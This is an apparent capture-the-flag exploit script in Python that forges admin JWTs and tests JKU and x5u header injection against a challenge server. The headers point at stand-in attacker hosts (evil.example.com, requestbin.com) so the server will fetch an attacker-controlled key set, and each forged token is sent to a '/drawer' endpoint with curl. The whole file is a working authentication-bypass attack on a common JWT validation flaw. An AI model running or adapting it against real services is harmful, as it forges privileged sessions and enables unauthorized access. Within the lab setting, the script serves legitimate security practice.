#!/usr/bin/env python3
"""Test JKU (JWK URL) injection — make server fetch JWKS from attacker URL.

If accepted, server trusts our published JWKS. We'd need to host a JWKS server.
First test: see if server tries to fetch from arbitrary URL when jku is set.
"""
import base64, json, subprocess
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes

def b64url(d):
    if isinstance(d, dict): d = json.dumps(d, separators=(',',':')).encode()
    return base64.urlsafe_b64encode(d).rstrip(b'=').decode()

priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
pn = priv.public_key().public_numbers()
n_b64 = base64.urlsafe_b64encode(pn.n.to_bytes((pn.n.bit_length()+7)//8, 'big')).rstrip(b'=').decode()
e_b64 = base64.urlsafe_b64encode(pn.e.to_bytes(3, 'big')).rstrip(b'=').decode()
jwk_pub = {'kty':'RSA','kid':'front-desk-2026','use':'sig','alg':'RS256','n':n_b64,'e':e_b64}

base = {"iss":"paper-trail-office","aud":"paper-trail-visitors","sub":"X","name":"X",
        "role":"admin","iat":1779007434,"nbf":1779007434,"exp":1799999999}

def sign(header, payload):
    h_b64 = b64url(header); p_b64 = b64url(payload)
    sig = priv.sign(f'{h_b64}.{p_b64}'.encode(), padding.PKCS1v15(), hashes.SHA256())
    return f'{h_b64}.{p_b64}.{base64.urlsafe_b64encode(sig).rstrip(b"=").decode()}'

URL = 'https://paper-trail-f50b12dac0fe793c.tjc.tf'

# Test 1: jku pointing to attacker URL
# We can host JWKS at requestbin.com or some webhook service
# For now, just check if server reacts to jku
tests = [
    {'alg':'RS256','typ':'JWT','jku':'http://evil.example.com/jwks.json','kid':'front-desk-2026'},
    {'alg':'RS256','typ':'JWT','jku':'https://requestbin.com/jwks.json','kid':'front-desk-2026'},
    {'alg':'RS256','typ':'JWT','jku': URL + '/.well-known/jwks.json','kid':'front-desk-2026','jwk':jwk_pub},
    # x5u
    {'alg':'RS256','typ':'JWT','x5u':'http://evil.example.com/cert.pem','kid':'front-desk-2026'},
    # x5c (embed cert chain)
    {'alg':'RS256','typ':'JWT','x5c':['MIIC...'],'kid':'front-desk-2026'},
]

for header in tests:
    try:
        token = sign(header, base)
    except Exception as e:
        print(f'  HEADER {header}: SIGN ERR {e}')
        continue
    r = subprocess.run(['curl','-sL','-m','10', f'{URL}/drawer','-A','Mozilla/5.0','-b',f'paper_badge={token}'],
                       capture_output=True, text=True, timeout=15)
    body = r.stdout
    if 'tjctf{' in body: status = 'FLAG'
    elif 'rejected that badge' in body: status = 'REJ'
    elif 'drawer stays shut' in body: status = 'ROLE'
    elif 'badge is required' in body: status = 'NOBADGE'
    else: status = f'NEW({body[:200]})'
    keys = {k: header[k][:50] if isinstance(header[k], str) else type(header[k]).__name__ for k in header}
    print(f'  {keys}: {status}')
